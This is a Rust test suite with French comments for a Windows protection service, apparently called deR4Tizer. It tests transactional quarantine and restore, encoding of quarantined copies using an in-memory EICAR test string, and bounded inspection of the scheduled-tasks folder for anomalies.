    assert!(a.raisons.contains("n'a pas pu être écarté") && a.raisons.contains("pas remontée"));
    assert!(!a.raisons.contains("  "), "texte sans espaces doublés : {}", a.raisons);
}

// ------------------------------------------------------------ lot 1 bis : quarantaine et mise à l'écart sans perte

fn dossier_test(nom: &str) -> std::path::PathBuf {
    let d = std::env::temp_dir().join(format!("der4tizer-{nom}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}

/// SID du compte du test (propriétaire de ce qu'il crée) et SDDL de quarantaine pour le test : même forme que
/// celle du service, avec le compte du test à la place de SYSTEM (hors élévation, on ne peut pas donner un
/// fichier à SYSTEM)
fn sddl_test(d: &std::path::Path) -> (String, String) {
    let moi = crate::natif::lire_securite(d).unwrap().proprietaire;
    (moi.clone(), format!("O:{moi}D:P(A;;FA;;;SY)(A;;FA;;;BA)(A;;FA;;;{moi})"))
}

/// Écriture du manifeste pour les tests : vers un fichier, en échouant à l'appel numéro `echec` (0 : jamais)
struct Manifeste {
    fichier: std::path::PathBuf,
    appels: std::cell::Cell<u32>,
    echec: u32,
}

impl Manifeste {
    fn new(d: &std::path::Path, echec: u32) -> Self {
        Manifeste { fichier: d.join("quarantaine.json"), appels: std::cell::Cell::new(0), echec }
    }
    fn ecrire(&self, l: &[crate::reponse::ElementQuarantaine]) -> Result<(), String> {
        self.appels.set(self.appels.get() + 1);
        if self.appels.get() == self.echec {
            return Err("disque plein (simulé)".into());
        }
        crate::commun::ecrire_dans(&self.fichier, l)
    }
    fn lu(&self) -> Vec<crate::reponse::ElementQuarantaine> {
        serde_json::from_slice(&std::fs::read(&self.fichier).unwrap_or_default()).unwrap_or_default()
    }
}

#[test]
fn lot1bis_quarantaine_redemarrage_restauration() {
    use crate::protection::{trier_element, Tri};
    use crate::reponse::{quarantaine_transaction, EtatQuarantaine, SDDL_QUARANTAINE};
    let d = dossier_test("quarantaine");
    let (moi, sddl) = sddl_test(&d);
    let dq = d.join("quarantaine");
    let origine = d.join("Téléchargements").join("faux-positif.exe");
    std::fs::create_dir_all(origine.parent().unwrap()).unwrap();
    let contenu: Vec<u8> = (0..200_000u32).map(|i| (i * 7 % 251) as u8).collect();
    std::fs::write(&origine, &contenu).unwrap();
    let m = Manifeste::new(&d, 0);
    let mut liste = Vec::new();
    quarantaine_transaction(&dq, &mut liste, &origine, "id1", "test", &sddl, &|l| m.ecrire(l)).unwrap();
    assert!(!origine.exists(), "original retiré");
    assert_eq!(liste[0].etat(), EtatQuarantaine::Terminee);
    assert_eq!(m.lu(), liste, "manifeste enregistré");
    let copie = dq.join(liste[0].nom_fichier().unwrap());
    // Copie créée par le service avec ses droits : propriétaire celui du SDDL (en service, SYSTEM)
    let s = crate::natif::lire_securite(&copie).unwrap();
    assert_eq!(s.proprietaire, moi);
    assert!(s.protege);
    assert!(SDDL_QUARANTAINE.starts_with("O:SY"), "en service, propriétaire SYSTEM");
    // Redémarrage : une copie à SYSTEM est gardée par le tri
    assert_eq!(trier_element(false, Some(true)), Tri::Garder);
    // Copie modifiée : refus
    let mut altere = contenu.clone();
    altere[10] ^= 1;
    std::fs::write(&copie, &altere).unwrap();
    assert!(restaurer_test(&dq, &mut liste, "id1", &|l| m.ecrire(l)).unwrap_err().contains("modifiée"));
    std::fs::write(&copie, &contenu).unwrap();
    // Emplacement d'origine occupé : refus, rien d'écrasé
    std::fs::write(&origine, b"autre").unwrap();
    assert!(restaurer_test(&dq, &mut liste, "id1", &|l| m.ecrire(l)).is_err());
    assert_eq!(std::fs::read(&origine).unwrap(), b"autre");
    std::fs::remove_file(&origine).unwrap();
    // Restauration : même contenu, copie et entrée retirées
    restaurer_test(&dq, &mut liste, "id1", &|l| m.ecrire(l)).unwrap();
    assert_eq!(std::fs::read(&origine).unwrap(), contenu);
    assert!(!copie.exists() && liste.is_empty() && m.lu().is_empty());
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot1bis_marque_internet_conservee() {
    use crate::reponse::{lire_marque_internet, migrer_quarantaine, quarantaine_transaction, ElementQuarantaine};
    let d = dossier_test("marque");
    let (_, sddl) = sddl_test(&d);
    let dq = d.join("quarantaine");
    let marque = "[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=https://exemple.invalid/setup.exe\r\n";
    let m = Manifeste::new(&d, 0);
    // Quarantaine puis restauration
    let f = d.join("setup.exe");
    std::fs::write(&f, b"MZ...").unwrap();
    std::fs::write(format!("{}:Zone.Identifier", f.display()), marque).unwrap();
    let mut liste = Vec::new();
    quarantaine_transaction(&dq, &mut liste, &f, "z1", "test", &sddl, &|l| m.ecrire(l)).unwrap();
    assert!(liste[0].zone_identifier.contains("ZoneId=3"));
    restaurer_test(&dq, &mut liste, "z1", &|l| m.ecrire(l)).unwrap();
    assert!(lire_marque_internet(&f).contains("ZoneId=3"), "marque réécrite sur le fichier restauré");
    // Migration d'une ancienne copie (déplacée avec son flux), puis restauration
    std::fs::write(dq.join("ancien.quarantaine"), b"MZ ancien").unwrap();
    std::fs::write(format!("{}:Zone.Identifier", dq.join("ancien.quarantaine").display()), marque).unwrap();
    let g = d.join("ancien.exe");
    let mut liste = vec![ElementQuarantaine { id: "ancien".into(), chemin_origine: g.display().to_string(), ..Default::default() }];
    migrer_quarantaine(&dq, &mut liste, &sddl, |_| Some(false), &|l| m.ecrire(l));
    assert!(liste[0].zone_identifier.contains("ZoneId=3"));
    restaurer_test(&dq, &mut liste, "ancien", &|l| m.ecrire(l)).unwrap();
    assert!(lire_marque_internet(&g).contains("ZoneId=3"));
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot1bis_ancien_fichier_quarantaine_migre_sans_perte() {
    use crate::reponse::{migrer_quarantaine, ElementQuarantaine};
    let d = dossier_test("migration");
    let (_, sddl) = sddl_test(&d);
    let dq = d.join("quarantaine");
    std::fs::create_dir_all(&dq).unwrap();
    // Avant la 4.3 : déplacé tel quel (propriétaire de l'utilisateur), sans empreinte, nom « <id>.quarantaine »
    std::fs::write(dq.join("ancien.quarantaine"), b"contenu d'origine").unwrap();
    std::fs::write(dq.join("confiance.quarantaine"), b"deja sur").unwrap();
    let origine = d.join("restaure.exe");
    let mut liste = vec![
        ElementQuarantaine { id: "ancien".into(), chemin_origine: origine.display().to_string(), ..Default::default() },
        ElementQuarantaine { id: "confiance".into(), chemin_origine: d.join("x").display().to_string(), ..Default::default() },
        ElementQuarantaine { id: "disparu".into(), chemin_origine: d.join("y").display().to_string(), ..Default::default() },
    ];
    let m = Manifeste::new(&d, 0);
    let messages = migrer_quarantaine(&dq, &mut liste, &sddl, |p| Some(p.ends_with("confiance.quarantaine")), &|l| m.ecrire(l));
    assert_eq!(messages.len(), 2, "{messages:?}");
    assert!(liste[0].fichier.starts_with("ancien-") && liste[0].sha256.len() == 64);
    assert!(!dq.join("ancien.quarantaine").exists());
    // Copies en clair réencodées, propriétaire de confiance ou non : plus rien du contenu en clair
    for e in &liste[..2] {
        let c = dq.join(&e.fichier);
        assert!(crate::reponse::est_encodee(&c), "{}", e.fichier);
        assert!(!contient(&std::fs::read(&c).unwrap(), b"contenu") && !contient(&std::fs::read(&c).unwrap(), b"deja sur"));
    }
    assert!(liste[1].fichier.starts_with("confiance-") && liste[1].sha256.len() == 64);
    assert!(liste[2].sha256.is_empty());
    assert_eq!(m.lu(), liste, "nouvelle copie enregistrée");
    restaurer_test(&dq, &mut liste, "ancien", &|l| m.ecrire(l)).unwrap();
    assert_eq!(std::fs::read(&origine).unwrap(), b"contenu d'origine");
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot1bis_decision_de_reprise() {
    use crate::reponse::{decision_reprise, EtatQuarantaine::*, Original::*, Reprise};
    // (état, original, copie présente) : toutes les combinaisons
    assert_eq!(decision_reprise(EnCours, Identique, true), Reprise::RetirerCopieEtEntree);
    assert_eq!(decision_reprise(EnCours, Different, true), Reprise::MarquerTerminee, "un autre fichier au même chemin : copie gardée");
    assert_eq!(decision_reprise(EnCours, Absent, true), Reprise::MarquerTerminee);
    assert_eq!(decision_reprise(EnCours, Identique, false), Reprise::RetirerEntree);
    assert_eq!(decision_reprise(EnCours, Different, false), Reprise::RetirerEntree);
    assert!(matches!(decision_reprise(EnCours, Absent, false), Reprise::Signaler(_)));
    for o in [Identique, Different, Absent] {
        assert_eq!(decision_reprise(Terminee, o, true), Reprise::Rien);
        assert!(matches!(decision_reprise(Terminee, o, false), Reprise::Signaler(_)));
    }
    assert_eq!(decision_reprise(Restauree, Identique, true), Reprise::RetirerCopieEtEntree);
    assert_eq!(decision_reprise(Restauree, Different, true), Reprise::RemettreTerminee);
    assert_eq!(decision_reprise(Restauree, Absent, true), Reprise::RemettreTerminee);
    assert_eq!(decision_reprise(Restauree, Identique, false), Reprise::RetirerEntree);
    assert_eq!(decision_reprise(Restauree, Different, false), Reprise::RetirerEntree);
    assert!(matches!(decision_reprise(Restauree, Absent, false), Reprise::Signaler(_)));
}

#[test]
fn lot1bis_echec_du_manifeste_etat_reel_des_fichiers() {
    use crate::reponse::{quarantaine_transaction, reprendre_quarantaine, EtatQuarantaine, ElementQuarantaine};
    use std::os::windows::fs::OpenOptionsExt;
    let d = dossier_test("transaction");
    let (_, sddl) = sddl_test(&d);
    let dq = d.join("quarantaine");
    let copies = || std::fs::read_dir(&dq).map(|l| l.count()).unwrap_or(0);

    // 1. Échec du premier enregistrement (« en_cours ») : copie retirée, original intact, rien d'enregistré
    let f = d.join("a.exe");
    std::fs::write(&f, b"AAA").unwrap();
    let m = Manifeste::new(&d, 1);
    let mut liste = Vec::new();
    assert!(quarantaine_transaction(&dq, &mut liste, &f, "a", "t", &sddl, &|l| m.ecrire(l)).is_err());
    assert_eq!(std::fs::read(&f).unwrap(), b"AAA");
    assert!(liste.is_empty() && copies() == 0 && m.lu().is_empty());

    // 2. Original impossible à supprimer (tenu ouvert) : copie et entrée retirées, original intact
    let m = Manifeste::new(&d, 0);
    {
        let _tenu = std::fs::OpenOptions::new().read(true).share_mode(0x1).open(&f).unwrap();
        assert!(quarantaine_transaction(&dq, &mut liste, &f, "a", "t", &sddl, &|l| m.ecrire(l)).is_err());
    }
    assert_eq!(std::fs::read(&f).unwrap(), b"AAA");
    assert!(liste.is_empty() && copies() == 0 && m.lu().is_empty());

    // 3. Échec du dernier enregistrement (« terminee ») : original supprimé, copie en place, entrée
    //    enregistrée « en_cours » ; la reprise au démarrage la termine
    let m = Manifeste::new(&d, 2);
    quarantaine_transaction(&dq, &mut liste, &f, "a", "t", &sddl, &|l| m.ecrire(l)).unwrap();
    assert!(!f.exists() && copies() == 1);
    let mut lu = m.lu();
    assert_eq!(lu[0].etat(), EtatQuarantaine::EnCours);
    reprendre_quarantaine(&dq, &mut lu);
    assert_eq!(lu[0].etat(), EtatQuarantaine::Terminee);
    let mut liste = lu;

    // 3 bis. « en_cours », original remplacé par un autre fichier au même chemin : la copie est gardée
    let mut autre_fichier = liste.clone();
    autre_fichier[0].etat = "en_cours".into();
    std::fs::write(&f, b"un autre fichier").unwrap();
    reprendre_quarantaine(&dq, &mut autre_fichier);
    assert_eq!(autre_fichier[0].etat(), EtatQuarantaine::Terminee);
    assert!(copies() == 1, "copie gardée");
    std::fs::remove_file(&f).unwrap();

    // 4. Restauration, échec de l'enregistrement « restauree » : fichier restauré retiré, copie et entrée intactes
    let m = Manifeste::new(&d, 1);
    assert!(restaurer_test(&dq, &mut liste, "a", &|l| m.ecrire(l)).is_err());
    assert!(!f.exists() && copies() == 1 && liste[0].etat() == EtatQuarantaine::Terminee);

    // 5. Dossier d'origine impossible à créer (un fichier à sa place) : erreur avant toute copie
    let bloque = d.join("bloque");
    std::fs::write(&bloque, b"").unwrap();
    let mut autre = liste.clone();
    autre[0].chemin_origine = bloque.join("sous").join("a.exe").display().to_string();
    let m = Manifeste::new(&d, 0);
    assert!(restaurer_test(&dq, &mut autre, "a", &|l| m.ecrire(l)).unwrap_err().contains("dossier d'origine"));
    assert!(copies() == 1 && m.appels.get() == 0, "rien de copié ni d'enregistré");

    // 6. Restauration interrompue après l'enregistrement « restauree » : la reprise retire la copie et l'entrée
    let m = Manifeste::new(&d, 2);
    restaurer_test(&dq, &mut liste, "a", &|l| m.ecrire(l)).unwrap();
    assert_eq!(std::fs::read(&f).unwrap(), b"AAA");
    let mut lu = m.lu();
    assert_eq!(lu[0].etat(), EtatQuarantaine::Restauree);
    std::fs::write(dq.join(lu[0].nom_fichier().unwrap()), b"AAA").unwrap(); // copie encore présente (retrait raté)
    reprendre_quarantaine(&dq, &mut lu);
    assert!(lu.is_empty() && copies() == 0);

    // 7. Copie orpheline (sans entrée) : signalée et conservée
    std::fs::write(dq.join("orpheline.quarantaine"), b"x").unwrap();
    let mut vide: Vec<ElementQuarantaine> = Vec::new();
    let messages = reprendre_quarantaine(&dq, &mut vide);
    assert!(messages.iter().any(|m| m.contains("orpheline")) && dq.join("orpheline.quarantaine").exists());
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot1bis_migration_echec_du_manifeste_ancienne_copie_gardee() {
    use crate::reponse::{migrer_quarantaine, ElementQuarantaine};
    let d = dossier_test("migration-echec");
    let (_, sddl) = sddl_test(&d);
    let dq = d.join("quarantaine");
    std::fs::create_dir_all(&dq).unwrap();
    std::fs::write(dq.join("ancien.quarantaine"), b"precieux").unwrap();
    let mut liste = vec![ElementQuarantaine { id: "ancien".into(), chemin_origine: d.join("x").display().to_string(), ..Default::default() }];
    let avant = liste.clone();
    let m = Manifeste::new(&d, 1);
    let messages = migrer_quarantaine(&dq, &mut liste, &sddl, |_| Some(false), &|l| m.ecrire(l));
    assert!(messages[0].contains("NON migrée"), "{messages:?}");
    assert_eq!(liste, avant, "entrée inchangée");
    assert_eq!(std::fs::read(dq.join("ancien.quarantaine")).unwrap(), b"precieux", "ancienne copie gardée");
    assert_eq!(std::fs::read_dir(&dq).unwrap().count(), 1, "nouvelle copie retirée");
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot1bis_deplacement_impossible_intact_et_echec_ferme() {
    use std::os::windows::fs::OpenOptionsExt;
    let d = dossier_test("intact");
    let f = d.join("config.json");
    std::fs::write(&f, b"{\"piege\":1}").unwrap();
    let mut ecartes = Vec::new();
    {
        // Tenu ouvert sans partage de suppression ; propriétaire déclaré non vérifié (à écarter)
        let _tenu = std::fs::OpenOptions::new().read(true).share_mode(0x1).open(&f).unwrap();
        crate::protection::trier_avec(&d, &d, &d.join("ecartes"), &mut ecartes, &|_| Some(false));
    }
    assert!(ecartes.iter().any(|e| e.starts_with("config.json") && e.contains("IMPOSSIBLE")), "{ecartes:?}");
    assert_eq!(std::fs::read(&f).unwrap(), b"{\"piege\":1}", "jamais supprimé");
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot1bis_creation_de_ecartes_impossible_intact_et_echec_ferme() {
    let d = dossier_test("sans-ecartes");
    let f = d.join("apprentissage.json");
    std::fs::write(&f, b"[]").unwrap();
    let mut ecartes = Vec::new();
    // Dossier de mise à l'écart impossible à créer (parent absent)
    crate::protection::trier_avec(&d, &d, &d.join("absent").join("ecartes"), &mut ecartes, &|_| Some(false));
    assert!(ecartes.iter().any(|e| e.starts_with("apprentissage.json") && e.contains("IMPOSSIBLE")), "{ecartes:?}");
    assert_eq!(std::fs::read(&f).unwrap(), b"[]", "jamais supprimé");
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn lot1bis_ecartes_suspect_mis_de_cote_sans_suppression() {
    let d = dossier_test("ecartes-suspect");
    let q = d.join("ecartes");
    std::fs::create_dir_all(&q).unwrap();
    std::fs::write(q.join("piece.json"), b"garde").unwrap();
    // Propriétaire déclaré non vérifié : ecartes est mis de côté
    crate::protection::preparer_quarantaine_avec(&q, &|_| Some(false)).unwrap();
    assert!(!q.exists());
    let suspect = std::fs::read_dir(&d).unwrap().flatten().find(|e| e.file_name().to_string_lossy().starts_with("ecartes-suspect-")).unwrap().path();
    assert_eq!(std::fs::read(suspect.join("piece.json")).unwrap(), b"garde", "contenu conservé");
    let _ = std::fs::remove_dir_all(&d);
}

fn contient(foin: &[u8], aiguille: &[u8]) -> bool {
    foin.windows(aiguille.len()).any(|w| w == aiguille)
}

/// Chaîne de test EICAR (68 octets), reconstituée en mémoire à partir d'octets décalés de +1 : elle ne figure
/// ni dans ce source ni dans le binaire de test (Defender supprimerait l'un ou l'autre), et n'est jamais
/// écrite sur le disque
fn eicar() -> Vec<u8> {
    const DECALES: &[u8] = &[89, 54, 80, 34, 81, 38, 65, 66, 81, 92, 53, 93, 81, 91, 89, 54, 53, 41, 81, 95, 42, 56, 68, 68, 42, 56,
        126, 37, 70, 74, 68, 66, 83, 46, 84, 85, 66, 79, 69, 66, 83, 69, 46, 66, 79, 85, 74, 87, 74, 83, 86, 84, 46, 85, 70, 84, 85,
        46, 71, 74, 77, 70, 34, 37, 73, 44, 73, 43];
    DECALES.iter().map(|o| o - 1).collect()
}

#[test]
fn lot1bis_copie_encodee_jamais_en_clair() {
    use crate::reponse::{encoder_flux, entete_encodage, est_encodee, nonce_de, quarantaine_transaction};
    // En mémoire : la chaîne EICAR encodée ne contient plus la chaîne, ni aucun de ses motifs de 8 octets
    let e = eicar();
    assert_eq!(e.len(), 68);
    let nonce = nonce_de("test.quarantaine");
    let mut encode = e.clone();
    encoder_flux(&nonce, 0, &mut encode);
    for w in e.windows(8) {
        assert!(!contient(&encode, w), "motif {:?}", String::from_utf8_lossy(w));
    }
    let mut decode = encode.clone();
    encoder_flux(&nonce, 0, &mut decode);
    assert_eq!(decode, e, "réversible");
    // Encodage par morceaux (positions) identique à l'encodage d'un seul tenant
    let mut morceaux = e.clone();
    let (a, b) = morceaux.split_at_mut(13);
    encoder_flux(&nonce, 0, a);
    encoder_flux(&nonce, 13, b);
    assert_eq!(morceaux, encode);
    assert_eq!(entete_encodage(&nonce).len(), 21);

    // Sur le disque : contenu très répétitif (le pire cas pour un XOR à clé courte), mis en quarantaine
    let d = dossier_test("encodage");
    let (_, sddl) = sddl_test(&d);
    let dq = d.join("quarantaine");
    let f = d.join("journal.txt");
    let contenu: Vec<u8> = b"ligne de test deR4Tizer, identique a chaque fois : 0123456789\r\n".repeat(3000);
    std::fs::write(&f, &contenu).unwrap();
    let m = Manifeste::new(&d, 0);
    let mut liste = Vec::new();
    quarantaine_transaction(&dq, &mut liste, &f, "enc", "test", &sddl, &|l| m.ecrire(l)).unwrap();
    let chemin_copie = dq.join(liste[0].nom_fichier().unwrap());
    let copie = std::fs::read(&chemin_copie).unwrap();
    assert!(est_encodee(&chemin_copie) && copie.starts_with(b"D4TQ"));
    for motif in [&b"ligne de test"[..], b"deR4Tizer", b"0123456789"] {
        assert!(!contient(&copie, motif), "motif en clair : {}", String::from_utf8_lossy(motif));
    }
    // Aucune fenêtre de 16 octets du contenu d'origine ne se retrouve dans la copie
    let fenetres: std::collections::HashSet<&[u8]> = contenu.windows(16).collect();
    assert!(!copie.windows(16).any(|w| fenetres.contains(w)));
    // Restauration identique à l'octet
    restaurer_test(&dq, &mut liste, "enc", &|l| m.ecrire(l)).unwrap();
    assert_eq!(std::fs::read(&f).unwrap(), contenu);
    let _ = std::fs::remove_dir_all(&d);
}

// ------------------------------------------------------------ lot 1 ter : opérations SYSTEM sur des chemins de l'utilisateur

/// Restauration de test à l'emplacement d'origine de l'entrée, avec la création sans lien (en service, la
/// même création se fait sous l'identité du propriétaire)
fn restaurer_test(dq: &std::path::Path, liste: &mut Vec<crate::reponse::ElementQuarantaine>, id: &str,
                  ecrire: crate::reponse::EcrireManifeste) -> Result<String, String> {
    let cible = std::path::PathBuf::from(&liste.iter().find(|e| e.id == id).ok_or("élément introuvable")?.chemin_origine);
    crate::reponse::restaurer_transaction(dq, liste, id, &cible, &crate::reponse::creer_sans_lien, ecrire)
}

#[test]
fn secrets_illisibles_issue_selon_la_cause() {
    use crate::notifications::message_secrets_illisibles as m;
    assert!(!m(true).contains("supprime "), "protection en échec : les secrets sont sans doute valides");
    assert!(m(true).contains("protection"));
    assert!(m(false).contains("supprime "));
}

/// Fichier, dossier, jonction, ou rien, sous le nom de la tâche (constaté en VM : un fichier empêche la création)
#[test]
fn relance_element_precree_ecarte() {
    use crate::relance::ecarter_precree as e;
    let d = dossier_taches("precree");
    let c = d.join("tache");
    e(&c).unwrap();
    std::fs::write(&c, "x").unwrap();
    e(&c).unwrap();
    assert!(!c.exists(), "fichier");
    std::fs::create_dir_all(c.join("sous")).unwrap();
    std::fs::write(c.join(r"sous\f"), "x").unwrap();
    e(&c).unwrap();
    assert!(!c.exists(), "dossier non vide");
    let garde = d.join("garde");
    std::fs::create_dir(&garde).unwrap();
    std::fs::write(garde.join("precieux"), "x").unwrap();
    jonction(&c, &garde);
    e(&c).unwrap();
    assert!(std::fs::symlink_metadata(&c).is_err(), "jonction retirée");
    assert!(garde.join("precieux").exists(), "ce qu'elle désigne reste");
    std::fs::remove_dir_all(&d).unwrap();
}

fn dossier_taches(nom: &str) -> std::path::PathBuf {
    let d = std::env::temp_dir().join(format!("d4t-taches-{nom}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}

fn bornes_taches() -> crate::persistance::BornesTaches {
    crate::persistance::BornesTaches { profondeur: 3, par_dossier: 50, enumeres: 1000, dossiers: 10, anomalies: 2 }
}

/// Audits de #102 et #103 : une jonction n'est pas suivie ; un fichier sans tâche enregistrée est une anomalie, pas une tâche
#[test]
fn taches_examen_jonction_et_fichier_sans_tache() {
    use crate::persistance::{examiner_dossier_taches as x, Fichier as F};
    let d = dossier_taches("jonction");
    std::fs::write(d.join("vraie"), "x").unwrap();
    std::fs::write(d.join("fausse"), "x").unwrap();
    jonction(&d.join("boucle"), &d);
    let mut b = bornes_taches();
    b.anomalies = 5;
    let mut a = x(&d, &b, &mut |n, _| if n == r"\vraie" { F::Enregistre } else { F::SansTache });
    a.sort();
    assert_eq!(a, [(r"\boucle".to_string(), "lien non suivi".to_string()), (r"\fausse".to_string(), "fichier sans tâche enregistrée".to_string())], "aucun parcours par la jonction");
    // Revérification impossible : pas de conclusion, pas d'alerte sur le fichier (D7)
    let a = x(&d, &b, &mut |_, _| F::Inconnu);
    assert!(!a.iter().any(|(_, m)| m == "fichier sans tâche enregistrée"), "{a:?}");
    assert!(a.iter().any(|(n, _)| n.contains("revérifications")), "{a:?}");
    std::fs::remove_dir(d.join("boucle")).unwrap();
    std::fs::remove_dir_all(&d).unwrap();
}

/// Rien n'est ouvert : un fichier tenu sans partage ne gêne pas l'examen. Le source n'ouvre rien (un verrou opportuniste ferait attendre)
#[test]
fn taches_examen_n_ouvre_aucun_fichier() {
    use std::os::windows::fs::OpenOptionsExt;
    let d = dossier_taches("ouvert");
    let f = d.join("tenu");
    std::fs::write(&f, "x").unwrap();
    let _tenu = std::fs::OpenOptions::new().read(true).share_mode(0).open(&f).unwrap();
    assert!(crate::persistance::examiner_dossier_taches(&d, &bornes_taches(), &mut |_, _| crate::persistance::Fichier::Enregistre).is_empty());
    let s = include_str!("persistance.rs").replace("\r\n", "\n");
    let a = s.find("pub(crate) fn examiner_dossier_taches").unwrap();
    let corps = &s[a..a + s[a..].find("\npub(crate) fn plafonner_nouvelles_taches").unwrap()];
    assert!(!corps.contains("File::open") && !corps.contains("fs::read(") && !corps.contains("OpenOptions") && !corps.contains("lire_securite"), "ouverture dans l'examen");
    assert!(s.contains("dossier.GetTasks(TASK_ENUM_HIDDEN.0)"), "tâches cachées non demandées");
    drop(_tenu);
    std::fs::remove_dir_all(&d).unwrap();
}

/// Correction du FP « tâches VS » : un orphelin du dossier des tâches n'est une anomalie que si son propriétaire
/// n'est pas de confiance. Un compte non privilégié ne peut forger un propriétaire SYSTEM/administrateurs, donc un
/// vrai fichier planté reste signalé ; un artefact d'installeur admin (propriétaire de confiance) ne l'est plus ;
/// propriétaire illisible → anomalie conservée (échec fermé)
#[test]
fn anomalie_sans_tache_selon_proprietaire() {
    use crate::persistance::anomalie_sans_tache as a;
    assert!(!a(Some(true)), "propriétaire de confiance : artefact d'installeur admin, pas une anomalie");
    assert!(a(Some(false)), "propriétaire non de confiance : fichier posé par un compte non privilégié, anomalie");
    assert!(a(None), "propriétaire illisible : anomalie conservée (échec fermé)");
}

/// D1, S106-04 : la revérification s'arrête au plafond d'anomalies : des fichiers vides ne font pas interroger le Planificateur sans fin
#[test]
fn taches_examen_appels_bornes() {
    let d = dossier_taches("appels");
    for i in 0..40 {
        std::fs::write(d.join(format!("f{i}")), "x").unwrap();
    }
    let mut appels = 0;
    let a = crate::persistance::examiner_dossier_taches(&d, &bornes_taches(), &mut |_, _| { appels += 1; crate::persistance::Fichier::SansTache });
    assert_eq!(appels, 2, "plus aucune interrogation une fois les anomalies au plafond");
    assert!(a.iter().any(|(n, _)| n.contains("anomalies")), "{a:?}");
    std::fs::remove_dir_all(&d).unwrap();
}

#[test]
fn taches_examen_borne() {
    use crate::persistance::{examiner_dossier_taches as x, Fichier as F};
    // Profondeur
    let d = dossier_taches("profondeur");
    std::fs::create_dir_all(d.join(r"a\b\c")).unwrap();
    std::fs::write(d.join(r"a\b\permis"), "x").unwrap();
    std::fs::write(d.join(r"a\b\c\trop-loin"), "x").unwrap();
    let a = x(&d, &bornes_taches(), &mut |_, _| F::SansTache);
    assert!(a.iter().any(|(n, _)| n == r"\a\b\permis"), "{a:?}");
    assert!(!a.iter().any(|(n, _)| n.contains("trop-loin")), "{a:?}");
    assert!(a.iter().any(|(n, _)| n.contains("profondeur")), "{a:?}");
    // Anomalies bornées
    let d2 = dossier_taches("anomalies");
    for i in 0..5 {
        std::fs::write(d2.join(format!("f{i}")), "x").unwrap();
    }
    let a = x(&d2, &bornes_taches(), &mut |_, _| F::SansTache);
    assert_eq!(a.iter().filter(|(_, m)| m == "fichier sans tâche enregistrée").count(), 2, "{a:?}");
    assert!(a.iter().any(|(n, _)| n.contains("anomalies")), "{a:?}");
    // Trop d'éléments dans un dossier : ses fichiers suivants ne sont plus examinés, ses sous-dossiers si (S103-08)
    let d3 = dossier_taches("racine");
    for i in 0..8 {
        std::fs::write(d3.join(format!("a{i}")), "x").unwrap();
    }
    std::fs::create_dir_all(d3.join("z")).unwrap();
    std::fs::write(d3.join(r"z\sans-tache"), "x").unwrap();
    let mut b = bornes_taches();
    b.par_dossier = 3;
    b.anomalies = 100;
    let a = x(&d3, &b, &mut |_, _| F::SansTache);
    assert!(a.iter().any(|(n, _)| n == r"\z\sans-tache"), "sous-dossier trouvé malgré la saturation : {a:?}");
    assert_eq!(a.iter().filter(|(n, _)| n.starts_with(r"\a")).count(), 3, "{a:?}");
    assert!(a.iter().any(|(n, _)| n.contains("éléments")), "{a:?}");
    // Borne dure, et dossiers
    let mut b = bornes_taches();
    b.enumeres = 2;
    b.anomalies = 100;
    assert!(x(&d3, &b, &mut |_, _| F::SansTache).iter().any(|(n, _)| n.contains("éléments")));
    let d4 = dossier_taches("dossiers");
    for i in 0..4 {
        std::fs::create_dir_all(d4.join(format!("d{i}"))).unwrap();
        std::fs::write(d4.join(format!(r"d{i}\f")), "x").unwrap();
    }
    let mut b = bornes_taches();
    b.dossiers = 2;
    b.anomalies = 100;
    let a = x(&d4, &b, &mut |_, _| F::SansTache);
    assert_eq!(a.iter().filter(|(_, m)| m == "fichier sans tâche enregistrée").count(), 2, "{a:?}");
    assert!(a.iter().any(|(n, _)| n.contains("dossiers")), "{a:?}");
    // Ces bornes ne rendent pas le relevé incomplet : les tâches sont lues ailleurs
    assert!(a.iter().all(|(n, _)| !n.contains("relevé incomplet")), "{a:?}");
    for x in [d, d2, d3, d4] {
        std::fs::remove_dir_all(x).unwrap();
    }
}

/// S106-01 : une entrée par action, désactivée dite, commande bornée, action inconnue signalée
#[test]
fn taches_entrees_par_action() {
    use crate::persistance::{entrees_de_tache as e, ActionTache as A};
    let mut l = Vec::new();
    e(&mut l, r"\a", true, &[A::Exec(r"c:\notepad.exe".into(), "".into()), A::Exec(r"c:\mal.exe".into(), "-y".into()), A::Com("{0358B920-0AC7-461F-98F4-58E32CD89148}".into()), A::Autre]);
    assert_eq!(l.len(), 4);
    assert_eq!((l[0].nom.as_str(), l[0].commande.as_str(), l[0].categorie.as_str()), (r"\a", r"c:\notepad.exe", "Tâche planifiée"));
    assert_eq!((l[1].nom.as_str(), l[1].commande.as_str()), (r"\a : action 2", r"c:\mal.exe -y"), "la seconde action a son entrée");
    assert!(l[2].commande.starts_with("COM {0358B920"));
    assert!(!l[3].anomalie, "elle vient de la tâche : dans la file, pas une anomalie du service (S106-21)");
    assert!(crate::persistance::evaluer(&l[3]).contains("action non reconnue"), "jugée suspecte");
    assert!(!l[0].anomalie && !l[1].anomalie);
    let mut l = Vec::new();
    e(&mut l, r"\b", false, &[A::Exec("x".into(), "".into())]);
    assert_eq!(l[0].nom, r"\b : désactivée");
    let mut l = Vec::new();
    e(&mut l, r"\c", true, &[]);
    assert!(!l[0].anomalie && crate::persistance::evaluer(&l[0]).contains("action non reconnue"), "tâche sans action : suspecte, dans la file");
}

/// R1 : une tâche ne peut pas prendre la clé d'une autre : « : » n'existe pas dans un nom de tâche
#[test]
fn taches_noms_sans_collision() {
    use crate::persistance::{entrees_de_tache as e, ActionTache as A};
    let x = || A::Exec("x".into(), "".into());
    let mut l = Vec::new();
    e(&mut l, r"\foo", true, &[x(), x()]);
    e(&mut l, r"\foo (action 2)", true, &[x()]);
    e(&mut l, r"\y", false, &[x()]);
    e(&mut l, r"\y (désactivée)", true, &[x()]);
    let cles: std::collections::HashSet<_> = l.iter().map(|c| c.cle.clone()).collect();
    assert_eq!(cles.len(), l.len(), "clés distinctes");
}

